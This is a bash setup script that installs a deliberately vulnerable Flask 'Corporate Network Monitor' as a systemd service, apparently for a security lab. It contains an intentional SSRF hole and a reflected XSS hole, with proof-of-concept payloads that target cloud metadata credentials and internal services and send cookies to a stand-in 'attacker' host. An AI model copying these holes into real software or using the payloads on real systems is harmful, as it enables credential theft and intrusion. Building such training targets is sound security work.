#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — Corporate Network Monitor
# Set      : Nginx Set
# Port     : 8080
# Service  : corp-netmon.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities:
#   [Server-Side] Server-Side Request Forgery (SSRF)
#     Endpoint : POST /probe
#     Vector   : 'target' parameter is used directly as a URL for a server-side
#                HTTP fetch with no allowlist or private-range blocking.
#     PoC      : target=http://169.254.169.254/latest/meta-data/
#                target=http://localhost:6379/   (Redis)
#                target=http://localhost:27017/  (MongoDB)
#                target=http://localhost:9990/   (JBoss management)
#
#   [Client-Side] Reflected Cross-Site Scripting (XSS)
#     Endpoint : GET /search?q=
#     Vector   : 'q' is interpolated into the template via Python f-string
#                BEFORE Jinja2 processes it — autoescaping never applies.
#     PoC      : /search?q=<script>fetch('http://attacker/?c='+document.cookie)</script>
# =============================================================================

set -euo pipefail

APP_NAME="corp-netmon"
APP_PORT=8080
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask -q

mkdir -p "${APP_DIR}/data"

# ── Flask Application ─────────────────────────────────────────────────────────
cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""Corporate Network Monitor — Internal IT Operations Tool"""

import os, sqlite3, urllib.request, urllib.error
from flask import Flask, request, render_template_string, redirect, url_for, g
from markupsafe import Markup

app     = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH  = os.path.join(BASE_DIR, 'data', 'netmon.db')

def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db

@app.teardown_appcontext
def close_db(e): getattr(g, '_db', None) and g._db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    c = sqlite3.connect(DB_PATH)
    c.execute('''CREATE TABLE IF NOT EXISTS hosts (
        id INTEGER PRIMARY KEY AUTOINCREMENT, hostname TEXT, ip TEXT,
        role TEXT, status TEXT DEFAULT "online")''')
    c.execute('''CREATE TABLE IF NOT EXISTS probes (
        id INTEGER PRIMARY KEY AUTOINCREMENT, target TEXT,
        result_code TEXT, result_body TEXT,
        ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    if c.execute('SELECT COUNT(*) FROM hosts').fetchone()[0] == 0:
        c.executemany('INSERT INTO hosts (hostname,ip,role,status) VALUES(?,?,?,?)', [
            ('dc01.corp.local',       '10.0.0.1',  'Domain Controller', 'online'),
            ('fw01.corp.local',       '10.0.0.254','Firewall',          'online'),
            ('proxy01.corp.local',    '10.0.1.1',  'HTTP Proxy',        'online'),
            ('dbsrv01.corp.local',    '10.0.0.20', 'Database Server',   'online'),
            ('backup01.corp.local',   '10.0.0.30', 'Backup Server',     'warning'),
            ('devbox01.corp.local',   '10.0.2.5',  'Dev Machine',       'offline'),
        ])
    c.commit(); c.close()

ACC = '#2563eb'   # blue accent

BASE = '''<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><title>Corp Network Monitor | Internal</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Arial,sans-serif;background:#0f172a;color:#e2e8f0;min-height:100vh}
.top{background:#1e293b;padding:12px 24px;display:flex;align-items:center;
      justify-content:space-between;border-bottom:2px solid {acc}}
.top h1{font-size:17px;color:{acc};letter-spacing:1px}
.top span{font-size:12px;color:#64748b}
nav{background:#1e293b;padding:8px 24px;display:flex;gap:14px;border-bottom:1px solid #334155}
nav a{color:#94a3b8;text-decoration:none;font-size:13px;padding:4px 10px;border-radius:3px}
nav a:hover{background:{acc};color:#fff}
.wrap{padding:22px;max-width:1100px;margin:0 auto}
.card{background:#1e293b;border:1px solid #334155;border-radius:5px;padding:18px;margin-bottom:18px}
.card h2{font-size:14px;color:{acc};margin-bottom:11px;border-bottom:1px solid #334155;padding-bottom:7px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#0f172a;padding:7px 9px;text-align:left;color:#94a3b8}
td{padding:6px 9px;border-bottom:1px solid #334155}
tr:hover td{background:#0f172a}
.b{padding:2px 7px;border-radius:3px;font-size:11px;font-weight:bold}
.on{background:#14532d;color:#4ade80}.wa{background:#451a03;color:#fb923c}
.of{background:#450a0a;color:#f87171}
input,select,textarea{background:#0f172a;color:#e2e8f0;border:1px solid #334155;
  padding:7px;border-radius:4px;width:100%;font-size:13px;margin-top:3px}
button{background:{acc};color:#fff;border:none;padding:7px 16px;
        border-radius:4px;cursor:pointer;font-size:13px;margin-top:8px}
label{font-size:12px;color:#94a3b8;display:block;margin-top:10px}
pre{white-space:pre-wrap;word-break:break-all;font-size:12px;
     background:#0f172a;padding:10px;border-radius:4px;max-height:300px;overflow:auto}
.footer{text-align:center;padding:14px;color:#334155;font-size:11px;
         border-top:1px solid #334155;margin-top:18px}
</style></head><body>
<div class="top"><h1>&#9670; Corporate Network Monitor</h1>
<span>Corp Internal &bull; Network Operations &bull; Confidential</span></div>
<nav><a href="/">Dashboard</a><a href="/hosts">Hosts</a>
<a href="/probe-tool">Probe Tool</a><a href="/search">Search</a></nav>
<div class="wrap">BODY</div>
<div class="footer">Network Operations Monitor &mdash; Internal Use Only</div>
</body></html>'''.replace('{acc}', ACC)

def render(body): return BASE.replace('BODY', body)

@app.route('/')
def index():
    db = get_db()
    hosts  = db.execute('SELECT * FROM hosts').fetchall()
    probes = db.execute('SELECT * FROM probes ORDER BY id DESC LIMIT 5').fetchall()
    on = sum(1 for h in hosts if h['status']=='online')
    wa = sum(1 for h in hosts if h['status']=='warning')
    of = sum(1 for h in hosts if h['status']=='offline')
    pr = ''.join(f'<tr><td>{p["id"]}</td><td>{p["target"]}</td>'
                 f'<td>{p["result_code"]}</td><td>{p["ts"]}</td></tr>'
                 for p in probes)
    body = f'''
    <div class="card"><h2>Network Summary</h2><table>
      <tr><th>Metric</th><th>Count</th></tr>
      <tr><td>Hosts Online</td><td><span class="b on">{on}</span></td></tr>
      <tr><td>Hosts Warning</td><td><span class="b wa">{wa}</span></td></tr>
      <tr><td>Hosts Offline</td><td><span class="b of">{of}</span></td></tr>
    </table></div>
    <div class="card"><h2>Recent Probes</h2><table>
      <tr><th>#</th><th>Target</th><th>Response</th><th>Time</th></tr>
      {pr}
    </table></div>'''
    return render(body)

@app.route('/hosts')
def hosts():
    rows = ''.join(
        f'<tr><td>{h["id"]}</td><td>{h["hostname"]}</td><td>{h["ip"]}</td>'
        f'<td>{h["role"]}</td><td><span class="b {h["status"][:2]}">{h["status"]}</span></td></tr>'
        for h in get_db().execute('SELECT * FROM hosts').fetchall()
    )
    body = f'''<div class="card"><h2>Host Inventory</h2><table>
    <tr><th>ID</th><th>Hostname</th><th>IP</th><th>Role</th><th>Status</th></tr>
    {rows}</table></div>'''
    return render(body)

@app.route('/probe-tool', methods=['GET','POST'])
def probe_tool():
    result = None
    if request.method == 'POST':
        target = request.form.get('target','').strip()
        if target:
            # ----------------------------------------------------------------
            # VULNERABILITY: Server-Side Request Forgery (SSRF)
            # The 'target' value is used directly as a URL — no allowlist,
            # no private-range check, no scheme restriction.
            # The server fetches the URL and returns the response body,
            # enabling attackers to reach internal services unreachable from
            # outside the network.
            # PoC: target=http://169.254.169.254/latest/meta-data/iam/security-credentials/
            #      target=http://localhost:6379/   → Redis response
            #      target=http://localhost:27017/  → MongoDB banner
            #      target=http://localhost:9990/   → JBoss mgmt
            # ----------------------------------------------------------------
            if not target.startswith('http'):
                target = 'http://' + target
            try:
                req = urllib.request.Request(
                    target,
                    headers={'User-Agent': 'CorpNetMon/1.0 (internal monitoring)'}
                )
                resp = urllib.request.urlopen(req, timeout=7)
                code = resp.getcode()
                body_bytes = resp.read(4096)
                body_text = body_bytes.decode('utf-8', errors='replace')
                result = {'code': code, 'body': body_text, 'error': None}
            except urllib.error.HTTPError as e:
                result = {'code': e.code, 'body': e.read(512).decode('utf-8','replace'), 'error': None}
            except Exception as ex:
                result = {'code': 'ERR', 'body': '', 'error': str(ex)}

            get_db().execute(
                'INSERT INTO probes (target,result_code,result_body) VALUES(?,?,?)',
                (target, str(result['code']), result['body'][:500])
            ); get_db().commit()

    res_html = ''
    if result:
        body_esc = result['body'].replace('<','&lt;').replace('>','&gt;')
        err_esc  = (result['error'] or '').replace('<','&lt;')
        res_html = f'''<div class="card"><h2>Probe Result</h2>
        <p>HTTP Status: <strong>{result["code"]}</strong></p>
        {'<p style="color:#f87171">Error: ' + err_esc + '</p>' if result["error"] else ''}
        <pre>{body_esc}</pre></div>'''

    body = f'''{res_html}
    <div class="card"><h2>Host Connectivity Probe</h2>
    <form method="POST" action="/probe-tool">
      <label>Target URL or IP</label>
      <input type="text" name="target" placeholder="http://host or IP address" required>
      <button type="submit">Run Probe</button>
    </form></div>'''
    return render(body)

@app.route('/search')
def search():
    q = request.args.get('q', '')
    results = []
    if q:
        results = get_db().execute(
            'SELECT * FROM hosts WHERE hostname LIKE ? OR ip LIKE ? OR role LIKE ?',
            (f'%{q}%', f'%{q}%', f'%{q}%')
        ).fetchall()

    rows = ''.join(
        f'<tr><td>{h["hostname"]}</td><td>{h["ip"]}</td>'
        f'<td>{h["role"]}</td><td><span class="b {h["status"][:2]}">{h["status"]}</span></td></tr>'
        for h in results
    )

    # -----------------------------------------------------------------------
    # VULNERABILITY: Reflected XSS
    # 'q' is injected into the f-string before render_template_string processes
    # it — Jinja2 autoescaping never sees the raw value, so any HTML/JS in q
    # is rendered verbatim in the browser.
    # PoC: /search?q=<script>fetch('http://attacker/?c='+document.cookie)</script>
    # -----------------------------------------------------------------------
    body = f'''
    <div class="card">
      <h2>Host Search</h2>
      <form method="GET" action="/search">
        <label>Search by hostname, IP, or role</label>
        <input type="text" name="q" value="{q}" placeholder="e.g. dc01 or 10.0.0">
        <button type="submit">Search</button>
      </form>
    </div>
    <div class="card">
      <h2>Results — Showing results for: {q}</h2>
      <table>
        <tr><th>Hostname</th><th>IP</th><th>Role</th><th>Status</th></tr>
        {rows if rows else '<tr><td colspan="4" style="color:#64748b">No results found.</td></tr>'}
      </table>
    </div>'''
    return render(body)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=8080, debug=False)
PYAPP

# ── Init DB ───────────────────────────────────────────────────────────────────
python3 << 'INIT'
import sqlite3, os
DB = '/opt/corp-netmon/data/netmon.db'
os.makedirs(os.path.dirname(DB), exist_ok=True)
c = sqlite3.connect(DB)
c.execute('''CREATE TABLE IF NOT EXISTS hosts (id INTEGER PRIMARY KEY AUTOINCREMENT,
hostname TEXT, ip TEXT, role TEXT, status TEXT DEFAULT "online")''')
c.execute('''CREATE TABLE IF NOT EXISTS probes (id INTEGER PRIMARY KEY AUTOINCREMENT,
target TEXT, result_code TEXT, result_body TEXT,
ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
if c.execute('SELECT COUNT(*) FROM hosts').fetchone()[0]==0:
    c.executemany('INSERT INTO hosts(hostname,ip,role,status) VALUES(?,?,?,?)', [
        ('dc01.corp.local','10.0.0.1','Domain Controller','online'),
        ('fw01.corp.local','10.0.0.254','Firewall','online'),
        ('proxy01.corp.local','10.0.1.1','HTTP Proxy','online'),
        ('dbsrv01.corp.local','10.0.0.20','Database Server','online'),
        ('backup01.corp.local','10.0.0.30','Backup Server','warning'),
        ('devbox01.corp.local','10.0.2.5','Dev Machine','offline')])
c.commit(); c.close()
print('[OK] Database initialised.')
INIT

chmod -R 755 "${APP_DIR}"
chown -R root:root "${APP_DIR}"

# ── Systemd unit ──────────────────────────────────────────────────────────────
cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Corporate Network Monitor
Documentation=https://corp.internal/it/netmon
After=network.target

[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5

[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 2

if systemctl is-active --quiet "${APP_NAME}.service"; then
    echo ""; echo "======================================================"
    echo "  SERVICE NAME : ${APP_NAME}.service"
    echo "  PORT         : ${APP_PORT}"
    echo "  STATUS       : $(systemctl is-active ${APP_NAME}.service)"
    echo "======================================================"
else
    journalctl -u "${APP_NAME}.service" -n 20 --no-pager 2>/dev/null || true
    exit 1
fi